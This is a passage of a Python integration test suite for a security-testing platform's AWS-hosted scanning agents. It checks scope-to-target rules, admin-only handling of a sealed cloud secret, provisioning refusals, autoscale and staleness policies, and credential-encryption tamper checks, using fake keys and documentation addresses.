"""Cloud Ghosts: scope-spawned targets, the AWS account, provisioning, blocks.

Four things ride on this branch and each is asserted where it can be:

  * Scope lines that name ONE host (an fqdn, a single v4 or v6 address)
    become targets the moment they are scoped; ranges, wildcards and
    exclusions never do, and pasting a line again adds nothing.
  * The cloud account is admin-only, and its secret access key is
    write-only: sealed at rest, never echoed, never in the audit log,
    and kept when a PUT leaves it out.
  * Provision / cycle / terminate / the Elastic IP sweep, in-process: a
    real `AwsFleet` over a FAKE EC2 client that enforces EC2's state
    rules (no associate on a pending instance, no release of a bound
    address). No boto3, no AWS account, no network: `cloudaws` takes
    `fleet=` for exactly this, and the HTTP routes that would build a
    real fleet are only driven down paths that refuse before one is
    built. The access test swaps `cloudaws.aws_client` for a fake STS.
  * A Ghost's block report, through the real heartbeat: the blocked
    work goes back to the pool, the reporting Ghost is not handed it
    again while the block stands, another Ghost is, and `cleared` lifts
    it.

The rotation loop in `main.py`'s lifespan is a closure on a two-minute
startup delay and cannot be reached from here; what it calls
(`cycle_ip`, `sweep_addresses`) is, and the setting that drives it
(`rotate_minutes`).
"""

# Run from anywhere: the suites import `app`, which lives one level up.
import pathlib as _pathlib
import sys as _sys

_sys.path.insert(0, str(_pathlib.Path(__file__).resolve().parents[1]))
import asyncio
import json
import os
import threading
import time
import urllib.error
import urllib.request
from datetime import UTC, datetime, timedelta

from _pg import connect

import app.autoscale as _autoscale

BASE = os.environ.get("ODDJOB_TEST_BASE", "http://127.0.0.1:8019")
ok = fail = 0


def check(l, c, e=""):
    global ok, fail
    if c: ok += 1; print(f"  PASS  {l} {e}")
    else: fail += 1; print(f"  FAIL  {l} {e}")


def call(p, m="GET", b=None, token=None, key=None, headers=None):
    r = urllib.request.Request(BASE + p, method=m)
    for k, v in (headers or {}).items():
        r.add_header(k, v)
    if b is not None:
        r.data = json.dumps(b).encode(); r.add_header("Content-Type", "application/json")
    if token: r.add_header("Authorization", f"Bearer {token}")
    if key: r.add_header("X-Ghost-Key", key)
    try:
        with urllib.request.urlopen(r, timeout=60) as x:
            raw = x.read(); return x.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try: return e.code, json.loads(raw)
        except Exception: return e.code, raw[:300]


def q(sql, args=()):
    with connect() as c:
        return c.execute(sql, args).fetchall()


def targets_of(code):
    return sorted(r[0] for r in q(
        "SELECT t.host FROM targets t JOIN projects p ON p.id = t.project_id "
        "WHERE p.code = %s", (code,)))


admin = call("/api/auth/setup", "POST",
             {"username": "root", "password": "root-password-1"})[1]["access_token"]
for u in ("bob", "carol", "dave"):
    call("/api/users", "POST", {"username": u, "password": f"{u}-password-1"}, token=admin)
bob = call("/api/auth/login", "POST", {"username": "bob", "password": "bob-password-1"})[1]["access_token"]
carol = call("/api/auth/login", "POST", {"username": "carol", "password": "carol-password-1"})[1]["access_token"]
dave = call("/api/auth/login", "POST", {"username": "dave", "password": "dave-password-1"})[1]["access_token"]

# =====================================================================
print("== scope lines that name one host become targets ==")
st, cr = call("/api/projects", "POST", {
    "code": "CLOUD-1", "name": "Cloud ghosts",
    "scope": ["app.acme.example", "198.51.100.10", "2001:db8::10",
              "203.0.113.0/24", "*.wild.acme.example", "!barred.acme.example"],
    "members": [{"username": "bob", "role": "user"},
                {"username": "carol", "role": "viewer"}],
}, token=admin)
check("project with scope created", st == 201, f"status={st} {str(cr)[:160]}")
kinds = sorted(e["kind"] for e in (cr or {}).get("scope", []))
check("all six lines classified",
      kinds == ["cidr", "fqdn", "fqdn", "ipv4", "ipv6", "wildcard"], str(kinds))
have = targets_of("CLOUD-1")
check("targets exist for exactly the fqdn, the v4 and the v6",
      have == ["198.51.100.10", "2001:db8::10", "app.acme.example"], str(have))
check("no target for the CIDR", "203.0.113.0/24" not in have)
check("no target for the wildcard", not any("*" in h for h in have))
check("no target for the excluded name", "barred.acme.example" not in have)
addr = sorted(r[0] for r in q(
    "SELECT a.address FROM target_addresses a JOIN projects p ON p.id = a.project_id "
    "WHERE p.code = 'CLOUD-1'"))
check("the IP targets carry their own address",
      "198.51.100.10" in addr and "2001:db8::10" in addr, str(addr))

st, _ = call("/api/projects/CLOUD-1/scope", "POST",
             {"lines": ["new.acme.example"]}, token=admin)
check("scope append accepted", st == 200, f"status={st}")
have = targets_of("CLOUD-1")
check("appending a new fqdn spawns its target", "new.acme.example" in have, str(have))
n_before = len(have)
st, _ = call("/api/projects/CLOUD-1/scope", "POST",
             {"lines": ["new.acme.example", "app.acme.example", "198.51.100.10"]},
             token=admin)
have = targets_of("CLOUD-1")
check("re-adding is idempotent: no duplicate targets",
      st == 200 and len(have) == n_before and len(set(have)) == len(have),
      f"status={st} {have}")
st, _ = call("/api/projects/CLOUD-1/scope", "POST",
             {"lines": ["192.0.2.0/24", "*.other.acme.example", "!gone.acme.example"]},
             token=admin)
have2 = targets_of("CLOUD-1")
check("appending a CIDR, a wildcard and an exclusion spawns nothing",
      st == 200 and have2 == have, f"status={st} {have2}")
st, _ = call("/api/projects/CLOUD-1/scope", "POST",
             {"lines": ["more.acme.example"], "included": False}, token=admin)
check("a batch put on the OUT list spawns nothing",
      st == 200 and "more.acme.example" not in targets_of("CLOUD-1"), f"status={st}")
st, _ = call("/api/projects/CLOUD-1/scope", "POST",
             {"lines": ["sneaky.acme.example"]}, token=bob)
check("a 'user' cannot add scope (so cannot spawn targets)",
      st == 403 and "sneaky.acme.example" not in targets_of("CLOUD-1"), f"status={st}")

# Out wins: an address added to the IN list inside a range already on
# the OUT list is barred, and create_target would refuse it — so the
# scope path does not stand it up either.
call("/api/projects/CLOUD-1/scope", "POST",
     {"lines": ["198.51.100.128/25"], "included": False}, token=admin)
st, _ = call("/api/projects/CLOUD-1/scope", "POST",
             {"lines": ["198.51.100.200", "deep.wild.acme.example"]}, token=admin)
have = targets_of("CLOUD-1")
check("an in-list address inside an excluded range spawns nothing",
      st == 200 and "198.51.100.200" not in have, f"status={st} {have}")
check("...while a name in the same batch still does",
      "deep.wild.acme.example" in have, str(have))

# A cloud provider's name is left to the subsystem that records it as
# `kind="cloud"` with its provider (assetwork._record_cloud).
st, _ = call("/api/projects/CLOUD-1/scope", "POST",
             {"lines": ["acme-assets.s3.amazonaws.com"]}, token=admin)
check("a cloud-provider hostname in scope spawns no bare host row",
      st == 200 and "acme-assets.s3.amazonaws.com" not in targets_of("CLOUD-1"),
      f"status={st}")

# =====================================================================
print("\n== the cloud account: admin only, secret write-only ==")
SECRET = "cloudtest-secret-access-key-not-real-0123456789"
SECRET2 = "cloudtest-second-secret-not-real-9876543210"
AKID = "AKID-CLOUDTEST-0001"
ACCT = "/api/ghosts/cloud?project=CLOUD-1"
st, a0 = call(ACCT, token=admin)
check("no account yet reads as null", st == 200 and a0 is None, f"status={st} {a0}")

st, a = call(ACCT, "PUT", {"access_key_id": AKID, "secret_key": SECRET,
                           "region": "us-east-1", "ghost_image": "example/ghost:test",
                           "server_url": "https://oddjob.acme.example"}, token=admin)
check("admin PUT accepted", st == 200, f"status={st} {str(a)[:200]}")
a = a or {}
check("secret_set is true", a.get("secret_set") is True, str(a.get("secret_set")))
check("access key id echoed", a.get("access_key_id") == AKID)
check("rotate_minutes defaults to 10", a.get("rotate_minutes") == 10, str(a.get("rotate_minutes")))
check("ghost_auto_update defaults to true", a.get("ghost_auto_update") is True,
      str(a.get("ghost_auto_update")))
check("new accounts use automatic Ghost memory sizing", "ghost_memory_limit_mib" in a
      and a["ghost_memory_limit_mib"] is None)
check("max_instances defaults to 10", a.get("max_instances") == 10)
check("no instances yet", a.get("live_instances") == 0)
check("the secret is not in the PUT response", SECRET not in json.dumps(a))
check("no field is even named after it", "secret_key" not in a and "secret_key_sealed" not in a,
      str(sorted(a)))
st, g = call(ACCT, token=admin)
check("GET shows the account", st == 200 and (g or {}).get("access_key_id") == AKID, f"status={st}")
check("the secret is not in the GET response", SECRET not in json.dumps(g))

blob = q("SELECT c.secret_key_sealed FROM cloud_accounts c JOIN projects p "
         "ON p.id = c.project_id WHERE p.code = 'CLOUD-1'")[0][0]
check("stored column is not the plaintext", blob and blob != SECRET and SECRET not in blob,
      str(blob)[:40])
leaks = q("SELECT count(*) FROM audit_events WHERE coalesce(detail, '') LIKE %s",
          (f"%{SECRET}%",))[0][0]
check("the secret is not in the audit log", leaks == 0, str(leaks))
check("but the account change is audited",
      q("SELECT count(*) FROM audit_events WHERE action = 'cloud.account'")[0][0] >= 1)

for v, want in ((0, 200), (1440, 200), (1441, 422), (-1, 422), (25, 200)):
    st, r = call(ACCT, "PUT", {"access_key_id": AKID, "rotate_minutes": v,
                               "ghost_image": "example/ghost:test",
                               "server_url": "https://oddjob.acme.example"}, token=admin)
    check(f"rotate_minutes={v} -> {want}", st == want
          and (want != 200 or (r or {}).get("rotate_minutes") == v), f"status={st}")
check("a refused value leaves the stored one alone",
      call(ACCT, token=admin)[1]["rotate_minutes"] == 25)
st, _ = call(ACCT, "PUT", {"access_key_id": AKID, "max_instances": 0}, token=admin)
check("max_instances 0 refused", st == 422, f"status={st}")

st, r = call(ACCT, "PUT", {"access_key_id": "AKID-CLOUDTEST-0002",
                           "ghost_image": "example/ghost:test",
                           "server_url": "https://oddjob.acme.example"}, token=admin)
blob2 = q("SELECT c.secret_key_sealed FROM cloud_accounts c JOIN projects p "
          "ON p.id = c.project_id WHERE p.code = 'CLOUD-1'")[0][0]
check("PUT without secret_key keeps the old secret",
      st == 200 and (r or {}).get("secret_set") is True and blob2 == blob,
      f"status={st} same_blob={blob2 == blob}")
st, r = call(ACCT, "PUT", {"access_key_id": AKID, "secret_key": "",
                           "ghost_image": "example/ghost:test",
                           "server_url": "https://oddjob.acme.example"}, token=admin)
check("...and so does an empty one",
      st == 200 and q("SELECT secret_key_sealed FROM cloud_accounts")[0][0] == blob)
st, r = call(ACCT, "PUT", {"access_key_id": AKID, "secret_key": SECRET2,
                           "ghost_image": "example/ghost:test",
                           "server_url": "https://oddjob.acme.example"}, token=admin)
blob3 = q("SELECT secret_key_sealed FROM cloud_accounts")[0][0]
check("a new secret replaces it", st == 200 and blob3 != blob, f"status={st}")
check("neither secret in that response",
      SECRET not in json.dumps(r) and SECRET2 not in json.dumps(r))

MEMORY = "/api/ghosts/cloud/memory-limit?project=CLOUD-1"
memory_body = {"ghost_memory_limit_mib": 1024}
st, r = call(MEMORY, "PUT", memory_body, token=admin)
check("project admin can set the effective memory limit", st == 200
      and r.get("ghost_memory_limit_mib") == 1024 and "access_key_id" not in r)
for bad in (127, 1_048_577, 1024.5, True):
    st, _ = call(MEMORY, "PUT", {"ghost_memory_limit_mib": bad}, token=admin)
    check(f"reject invalid memory limit {bad}", st == 422)
st, r = call(ACCT, "PUT", {"access_key_id": AKID, "ghost_image": "example/ghost:test",
                           "server_url": "https://oddjob.acme.example"}, token=admin)
check("older account writes leave the memory limit and secret intact", st == 200
      and r.get("ghost_memory_limit_mib") == 1024 and r.get("secret_set") is True)

print("\n== ...and nobody below project admin can touch it ==")
for who, tok in (("user", bob), ("readonly", carol)):
    st, r = call(ACCT, token=tok)
    check(f"{who} cannot read the account", st == 403, f"status={st}")
    check(f"{who}'s refusal does not leak the secret",
          SECRET2 not in json.dumps(r) if isinstance(r, (dict, list)) else True)
    st, _ = call(ACCT, "PUT", {"access_key_id": "AKID-HIJACK", "secret_key": "x" * 20},
                 token=tok)
    check(f"{who} cannot set the account", st == 403, f"status={st}")
    st, _ = call(MEMORY, "PUT", memory_body, token=tok)
    check(f"{who} cannot set the memory limit", st == 403, f"status={st}")
    st, _ = call(ACCT, "DELETE", token=tok)
    check(f"{who} cannot delete the account", st == 403, f"status={st}")
    st, _ = call("/api/ghosts/cloud/provision?project=CLOUD-1", "POST", {"count": 1}, token=tok)
    check(f"{who} cannot provision", st == 403, f"status={st}")
st, _ = call(ACCT, token=dave)
check("a non-member is not told the project exists", st in (403, 404), f"status={st}")
check("the refused PUTs changed nothing",
      call(ACCT, token=admin)[1]["access_key_id"] == AKID
      and q("SELECT secret_key_sealed FROM cloud_accounts")[0][0] == blob3)

print("\n== provision over HTTP refuses before any fleet is built ==")
call("/api/projects", "POST", {"code": "CLOUD-2", "name": "No account"}, token=admin)
st, _ = call("/api/ghosts/cloud/provision?project=CLOUD-2", "POST", {"count": 1}, token=admin)
check("provision with no account is 409", st == 409, f"status={st}")
st, _ = call("/api/ghosts/cloud/provision?project=CLOUD-1", "POST", {"count": 0}, token=admin)
check("count 0 refused", st == 422, f"status={st}")
st, _ = call("/api/ghosts/cloud/provision?project=CLOUD-1", "POST", {"count": 51}, token=admin)
check("count 51 refused", st == 422, f"status={st}")
call(ACCT, "PUT", {"access_key_id": AKID, "max_instances": 1,
                   "ghost_image": "example/ghost:test",
                   "server_url": "https://oddjob.acme.example"}, token=admin)
st, r = call("/api/ghosts/cloud/provision?project=CLOUD-1", "POST", {"count": 2}, token=admin)
check("over the ceiling is 400 and names it", st == 400 and "ceiling" in json.dumps(r),
      f"status={st} {str(r)[:160]}")
check("...and launched no agent rows",
      q("SELECT count(*) FROM agents WHERE cloud_account_id IS NOT NULL")[0][0] == 0)
st, _ = call("/api/ghosts/cloud/999999/cycle", "POST", token=admin)
check("cycle of a ghost that does not exist is 404", st == 404, f"status={st}")
st, _ = call("/api/ghosts/cloud/999999/terminate", "POST", token=admin)
check("terminate of a ghost that does not exist is 404", st == 404, f"status={st}")

print("\n== the URL provisioned ghosts dial, and whether they verify it ==")
PROV = "/api/ghosts/cloud/provision?project=CLOUD-1"
BASE_ACCT = {"access_key_id": AKID, "max_instances": 1,
             "ghost_image": "example/ghost:test"}
st, a = call(ACCT, token=admin)
check("ghost_insecure defaults to false",
      st == 200 and (a or {}).get("ghost_insecure") is False, str(a)[:200])
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example",
                           "ghost_insecure": True}, token=admin)
check("ghost_insecure is accepted on PUT", st == 200
      and (a or {}).get("ghost_insecure") is True, f"status={st} {str(a)[:200]}")
check("...stored", q("SELECT ghost_insecure FROM cloud_accounts c JOIN projects p "
                     "ON p.id = c.project_id WHERE p.code = 'CLOUD-1'")[0][0] is True)
check("...and read back", call(ACCT, token=admin)[1].get("ghost_insecure") is True)
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example"},
             token=admin)
check("a PUT that leaves it out turns it off (the form always sends it)",
      st == 200 and (a or {}).get("ghost_insecure") is False, str(a)[:200])
check("an explicit server_url is the effective one, with no problem",
      (a or {}).get("effective_server_url") == "https://oddjob.acme.example"
      and (a or {}).get("server_url_problem") is None, str(a)[:300])

# ghost_auto_update rides the same PUT and is on unless the form turns it off.
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example",
                           "ghost_auto_update": False}, token=admin)
check("ghost_auto_update is accepted on PUT", st == 200
      and (a or {}).get("ghost_auto_update") is False, f"status={st} {str(a)[:200]}")
check("...stored", q("SELECT ghost_auto_update FROM cloud_accounts c JOIN projects p "
                     "ON p.id = c.project_id WHERE p.code = 'CLOUD-1'")[0][0] is False)
check("...and read back", call(ACCT, token=admin)[1].get("ghost_auto_update") is False)
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example"},
             token=admin)
check("a PUT that leaves it out turns it back on (the form always sends it)",
      st == 200 and (a or {}).get("ghost_auto_update") is True, str(a)[:200])

# Autoscaling config rides the same PUT. Off by default, min 1, max unset.
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example"},
             token=admin)
check("autoscale_enabled defaults off", st == 200
      and (a or {}).get("autoscale_enabled") is False, f"status={st} {str(a)[:200]}")
check("autoscale_hours defaults to 0.25 (fifteen minutes)",
      (a or {}).get("autoscale_hours") == 0.25, str(a)[:200])
check("autoscale_min defaults to 1", (a or {}).get("autoscale_min") == 1)
check("autoscale_max defaults to unset", (a or {}).get("autoscale_max") is None)
check("autoscale_regions defaults to all (empty list)",
      (a or {}).get("autoscale_regions") == [])
check("autoscale_recycle_stale defaults on",
      (a or {}).get("autoscale_recycle_stale") is True, str(a)[:200])
# Turn it on with a threshold, a region whitelist and explicit bounds, and
# turn recycling OFF to prove the switch rides the same PUT.
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example",
                           "autoscale_enabled": True, "autoscale_hours": 2.5,
                           "autoscale_regions": ["us-east-1", "us-west-2"],
                           "autoscale_min": 2, "autoscale_max": 8,
                           "autoscale_recycle_stale": False}, token=admin)
check("autoscale config accepted", st == 200
      and (a or {}).get("autoscale_enabled") is True
      and (a or {}).get("autoscale_hours") == 2.5
      and (a or {}).get("autoscale_min") == 2
      and (a or {}).get("autoscale_max") == 8
      and (a or {}).get("autoscale_recycle_stale") is False
      and (a or {}).get("autoscale_regions") == ["us-east-1", "us-west-2"],
      f"status={st} {str(a)[:300]}")
check("...stored as a comma list",
      q("SELECT autoscale_regions FROM cloud_accounts c JOIN projects p "
        "ON p.id = c.project_id WHERE p.code = 'CLOUD-1'")[0][0] == "us-east-1,us-west-2")
check("...and read back", call(ACCT, token=admin)[1].get("autoscale_min") == 2)
# min below 1 is refused; max at or below min is refused (strict: min==max is
# a fixed-size fleet, which is "autoscaling off", not a scaling range).
st, _ = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example",
                           "autoscale_min": 0}, token=admin)
check("autoscale_min 0 refused", st == 422, f"status={st}")
st, _ = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example",
                           "autoscale_min": 5, "autoscale_max": 3}, token=admin)
check("autoscale_max below min refused", st == 422, f"status={st}")
st, _ = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example",
                           "autoscale_min": 5, "autoscale_max": 5}, token=admin)
check("autoscale_max equal to min refused (strict min<max)", st == 422, f"status={st}")
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example",
                           "autoscale_min": 2, "autoscale_max": 200}, token=admin)
check("autoscale_max above the old 100 cap is now accepted (IP headroom is the real limit)",
      st == 200 and (a or {}).get("autoscale_max") == 200, f"status={st} {str(a)[:200]}")
# Reset to defaults for the rest of the suite.
call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example"}, token=admin)

# The ETA math is a pure function: no DB, no fleet. Clearing 20 tasks that take
# 180 s each across a fleet of 5 parallel slots is 12 min; a known kind uses its
# measured average, an unknown kind the default.
check("eta_seconds: 20 tasks x 180s / cap 5 == 720s",
      _autoscale.eta_seconds({"nmap": 20}, {}, 5) == 720.0)
check("eta_seconds: measured average beats the default",
      _autoscale.eta_seconds({"nmap": 10}, {"nmap": 60.0}, 1) == 600.0)
check("eta_seconds: capacity floors at 1 (scale from zero)",
      _autoscale.eta_seconds({"nmap": 4}, {"nmap": 300.0}, 0) == 1200.0)
check("wants_scale_up: 7h of work over a 6h threshold",
      _autoscale.wants_scale_up(7 * 3600, 6) is True
      and _autoscale.wants_scale_up(5 * 3600, 6) is False)
check("wants_scale_down: under 15 min of work left",
      _autoscale.wants_scale_down(10 * 60) is True
      and _autoscale.wants_scale_down(20 * 60) is False)

# Staleness is a pure policy too: a Ghost a MINOR behind the server is stale
# (patch drift is watchtower's job and would thrash on the per-commit build
# bumps), an unreadable version is never stale, and a dev suffix reads as the
# release it is built on.
check("_is_stale: a minor behind is stale",
      _autoscale._is_stale("0.6.13", "0.8.3") is True
      and _autoscale._is_stale("0.7.9", "0.8.0") is True)
check("_is_stale: same minor, any patch, is current",
      _autoscale._is_stale("0.8.0", "0.8.3") is False
      and _autoscale._is_stale("0.8.9", "0.8.3") is False)
check("_is_stale: ahead is never stale",
      _autoscale._is_stale("0.9.0", "0.8.3") is False
      and _autoscale._is_stale("1.0.0", "0.8.3") is False)
check("_is_stale: a dev suffix reads as its release",
      _autoscale._is_stale("0.8.3-dev-123", "0.8.3") is False
      and _autoscale._is_stale("0.6.0-dev", "0.8.3") is True)
check("_is_stale: an unreadable version is never stale (no recycle on bad data)",
      _autoscale._is_stale(None, "0.8.3") is False
      and _autoscale._is_stale("garbage", "0.8.3") is False
      and _autoscale._is_stale("0.6.0", "") is False)

# The recycle DECISION is pure: given the fleet, which one Ghost to cordon.
from app.models import Agent as _Agent  # noqa: E402

_rnow = datetime.now(UTC)


def _rag(ver, drain=False, retired=False, seen=None):
    return _Agent(name=f"g-{ver}", version=ver, last_seen=seen,
                  drain_requested_at=(_rnow if drain else None),
                  retired_at=(_rnow if retired else None))


# _r_cur is the "current" Ghost, so its version must track the SERVER's
# actual version, not a literal: _recycle_victim compares the fleet against
# the live VERSION, so hardcoding a release here (it was "0.8.3") makes the
# "nothing a minor behind" case fail the moment the server's minor rolls
# (0.8.x -> 0.9.0 did exactly that). The two stale fixtures stay literal:
# 0.6.x/0.5.0 are a minor behind every release this will ever run under.
_r_old, _r_older, _r_cur = _rag("0.6.13"), _rag("0.5.0"), _rag(_autoscale.VERSION)
check("_recycle_victim: cordons the OLDEST stale Ghost",
      _autoscale._recycle_victim([_r_cur, _r_old, _r_older],
                                 [_r_cur, _r_old, _r_older], True) is _r_older)
check("_recycle_victim: the off switch means never",
      _autoscale._recycle_victim([_r_old], [_r_old], False) is None)
check("_recycle_victim: nothing a minor behind means none",
      _autoscale._recycle_victim([_r_cur], [_r_cur], True) is None)
check("_recycle_victim: one recycle in flight — a draining Ghost blocks another",
      _autoscale._recycle_victim([_r_old], [_r_old, _rag("0.6.0", drain=True)],
                                 True) is None)
check("_recycle_victim: a drained-AND-terminated Ghost no longer blocks",
      _autoscale._recycle_victim([_r_old],
                                 [_r_old, _rag("0.6.0", drain=True, retired=True)],
                                 True) is _r_old)

# Dead-Ghost reaping: a Ghost that stopped calling home is cycled. Both the
# predicate and the per-tick selector are pure, so the decision is checked
# without a cloud; the terminate side effect lives in _account_tick.
_fresh = _rag("0.8.6", seen=_rnow)
_edge = _rag("0.8.6", seen=_rnow - timedelta(minutes=9))
_silent = _rag("0.8.6", seen=_rnow - timedelta(minutes=11))
_never = _rag("0.8.6", seen=None)
check("_is_dead: silent past DEAD_AFTER (10m) is dead",
      _autoscale._is_dead(_silent, _rnow) is True)
check("_is_dead: a recent heartbeat, even at 9m, is alive",
      _autoscale._is_dead(_fresh, _rnow) is False
      and _autoscale._is_dead(_edge, _rnow) is False)
check("_is_dead: a Ghost that never checked in is NOT dead (launch in progress)",
      _autoscale._is_dead(_never, _rnow) is False)
check("_is_dead: a naive last_seen is read as UTC, not crashed",
      _autoscale._is_dead(
          _rag("0.8.6", seen=(_rnow - timedelta(minutes=11)).replace(tzinfo=None)),
          _rnow) is True)
_drain_dead = _rag("0.8.6", seen=_rnow - timedelta(minutes=20), drain=True)
check("_dead: selects every silent Ghost -- draining or not -- and no live one",
      _autoscale._dead([_fresh, _silent, _never, _drain_dead], _rnow)
      == [_silent, _drain_dead])
check("_dead: an all-live fleet reaps nothing",
      _autoscale._dead([_fresh, _edge, _never], _rnow) == [])

# Stalled-launch reaping: a Ghost whose instance came up but whose agent never
# enrolled (NULL last_seen, cloud_state running/provisioning) past ENROLL_DEADLINE
# counts as live and PINS THE FLOOR. `_is_dead` leaves it alone (it never beat),
# so this predicate is the "launch timeout" that catches it. Pure, like _is_dead.
def _sag(state, created_min_ago, seen=None, drain=False):
    return _Agent(name=f"s-{state}", cloud_state=state, last_seen=seen,
                  created_at=_rnow - timedelta(minutes=created_min_ago),
                  drain_requested_at=(_rnow if drain else None))


check("_is_launch_stalled: running, never enrolled, past 10m is stalled",
      _autoscale._is_launch_stalled(_sag("running", 12), _rnow) is True)
check("_is_launch_stalled: provisioning, never enrolled, past 10m is stalled",
      _autoscale._is_launch_stalled(_sag("provisioning", 12), _rnow) is True)
check("_is_launch_stalled: still inside the deadline is NOT stalled (still booting)",
      _autoscale._is_launch_stalled(_sag("running", 2), _rnow) is False
      and _autoscale._is_launch_stalled(_sag("running", 9), _rnow) is False)
# The boundary moved from 15 to 10 minutes: a Ghost that never dialled home
# within ten minutes of its instance coming up is dead on arrival and cycled.
check("_is_launch_stalled: just past 10m is stalled, just inside is not",
      _autoscale._is_launch_stalled(_sag("running", 11), _rnow) is True
      and _autoscale._is_launch_stalled(_sag("running", 10), _rnow) is False)
check("_is_launch_stalled: a Ghost that enrolled (has last_seen) is not stalled",
      _autoscale._is_launch_stalled(_sag("running", 20, seen=_rnow), _rnow) is False)
check("_is_launch_stalled: cycling is excluded -- it enrolled on an earlier address",
      _autoscale._is_launch_stalled(_sag("cycling", 20), _rnow) is False)
check("_is_launch_stalled: a draining Ghost is already on its way out, not stalled",
      _autoscale._is_launch_stalled(_sag("running", 20, drain=True), _rnow) is False)
check("_is_launch_stalled: a terminated/error row is not a live-counting stall",
      _autoscale._is_launch_stalled(_sag("terminated", 20), _rnow) is False
      and _autoscale._is_launch_stalled(_sag("error", 20), _rnow) is False)
check("_is_launch_stalled: a naive created_at is read as UTC, not crashed",
      _autoscale._is_launch_stalled(
          _Agent(name="s-naive", cloud_state="running", last_seen=None,
                 created_at=(_rnow - timedelta(minutes=20)).replace(tzinfo=None)),
          _rnow) is True)
_st_run, _st_prov = _sag("running", 20), _sag("provisioning", 18)
_st_boot = _sag("running", 2)
_st_live = _sag("running", 20, seen=_rnow)
_st_cyc, _st_drain = _sag("cycling", 30), _sag("running", 20, drain=True)
check("_launch_stalled: selects every stalled launch and nothing live or booting",
      _autoscale._launch_stalled(
          [_st_run, _st_prov, _st_boot, _st_live, _st_cyc, _st_drain], _rnow)
      == [_st_run, _st_prov])

# Explicit http:// is the operator's call: it gets past the URL check and
# stops at the ceiling (max 1, asked for 2) -- before any fleet is built.
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": "http://oddjob.acme.example"},
             token=admin)
check("an explicit http:// server_url is saved", st == 200
      and (a or {}).get("server_url") == "http://oddjob.acme.example", f"status={st}")
check("...and is not flagged", (a or {}).get("server_url_problem") is None, str(a)[:300])
st, r = call(PROV, "POST", {"count": 2}, token=admin)
check("provision over an EXPLICIT http:// URL is allowed (reaches the ceiling)",
      st == 400 and "ceiling" in json.dumps(r), f"status={st} {str(r)[:200]}")

# Blank server_url: the fallback is this request's own address. The test
# server is plain http on 127.0.0.1, so with no forwarded headers the
# guess is http:// -- refused, and the refusal says what to set.
st, a = call(ACCT, "PUT", {**BASE_ACCT, "server_url": None}, token=admin)
check("server_url cleared", st == 200 and (a or {}).get("server_url") is None)
check("GET with no proxy headers: effective URL is the plain-http guess, flagged",
      (a or {}).get("effective_server_url", "").startswith("http://")
      and "Server URL" in ((a or {}).get("server_url_problem") or ""), str(a)[:400])
st, r = call(PROV, "POST", {"count": 2}, token=admin)
check("provision over a GUESSED http:// URL is 409", st == 409, f"status={st} {str(r)[:200]}")
check("...telling the operator to set Server URL (https://...)",
      "Server URL" in json.dumps(r) and "https://" in json.dumps(r), str(r)[:300])
check("...and launched nothing",
      q("SELECT count(*) FROM agents WHERE cloud_account_id IS NOT NULL")[0][0] == 0)

FWD = {"X-Forwarded-Proto": "https", "X-Forwarded-Host": "oddjob.acme.example"}
st, a = call(ACCT, token=admin, headers=FWD)
check("behind the proxy, the fallback uses X-Forwarded-Proto/-Host",
      st == 200 and (a or {}).get("effective_server_url") == "https://oddjob.acme.example"
      and (a or {}).get("server_url_problem") is None, str(a)[:300])
st, r = call(PROV, "POST", {"count": 2}, token=admin, headers=FWD)
check("...and provision is not refused over it (reaches the ceiling)",
      st == 400 and "ceiling" in json.dumps(r), f"status={st} {str(r)[:200]}")
st, r = call(PROV, "POST", {"count": 2}, token=admin,
             headers={"X-Forwarded-Proto": "https"})
check("X-Forwarded-Proto alone is enough to make it https",
      st == 400 and "ceiling" in json.dumps(r), f"status={st} {str(r)[:200]}")

# Put it back the way the later sections expect.
call(ACCT, "PUT", {**BASE_ACCT, "server_url": "https://oddjob.acme.example"},
     token=admin)

# =====================================================================
print("\n== cloudcrypto ==")
from app import agentcrypto, cloudaws, cloudblock, cloudcrypto  # noqa: E402

s1 = cloudcrypto.seal_secret(SECRET)
s2 = cloudcrypto.seal_secret(SECRET)
check("round trip", cloudcrypto.open_secret(s1) == SECRET)
check("sealing is randomised (fresh nonce)", s1 != s2)
check("the blob does not carry the plaintext", SECRET not in s1)
check("the server's stored blob opens in-process to the last secret set",
      cloudcrypto.open_secret(blob3) == SECRET2)


def _flip(b):
    i = len(b) // 2
    return b[:i] + ("A" if b[i] != "A" else "B") + b[i + 1:]


check("a tampered blob is refused (None, not an exception)",
      cloudcrypto.open_secret(_flip(s1)) is None)
check("a truncated blob is refused", cloudcrypto.open_secret(s1[:-4]) is None)
check("garbage is refused", cloudcrypto.open_secret("!!not base64!!") is None)
check("None and empty are None",
      cloudcrypto.open_secret(None) is None and cloudcrypto.open_secret("") is None)
check("a blob under a different key is refused",
      cloudcrypto.open_secret(agentcrypto.seal(os.urandom(32), b"x", b"cloud-credential")) is None)
check("a blob under the right key but another AAD is refused",
      cloudcrypto.open_secret(agentcrypto.seal(cloudcrypto._key(), b"x", b"other")) is None)
check("unicode survives", cloudcrypto.open_secret(cloudcrypto.seal_secret("clé-ünï")) == "clé-ünï")

# =====================================================================
print("\n== provision / cycle / terminate against a fake fleet ==")
from pydantic import ValidationError  # noqa: E402
from sqlalchemy import func, select  # noqa: E402

from app.db import SessionLocal  # noqa: E402
from app.models import (  # noqa: E402
    Agent,
    AgentTask,
    CloudAccount,
    GhostBlock,
    Project,
    ShellSession,
)
from app.routers.agents import BlockReport  # noqa: E402

# _capacity reads the fleet's live task slots, and it must not CRASH doing it.
# It queried a column that does not exist (Agent.last_seen_at; the column is
# last_seen), so every autoscale tick raised AttributeError before reaching any
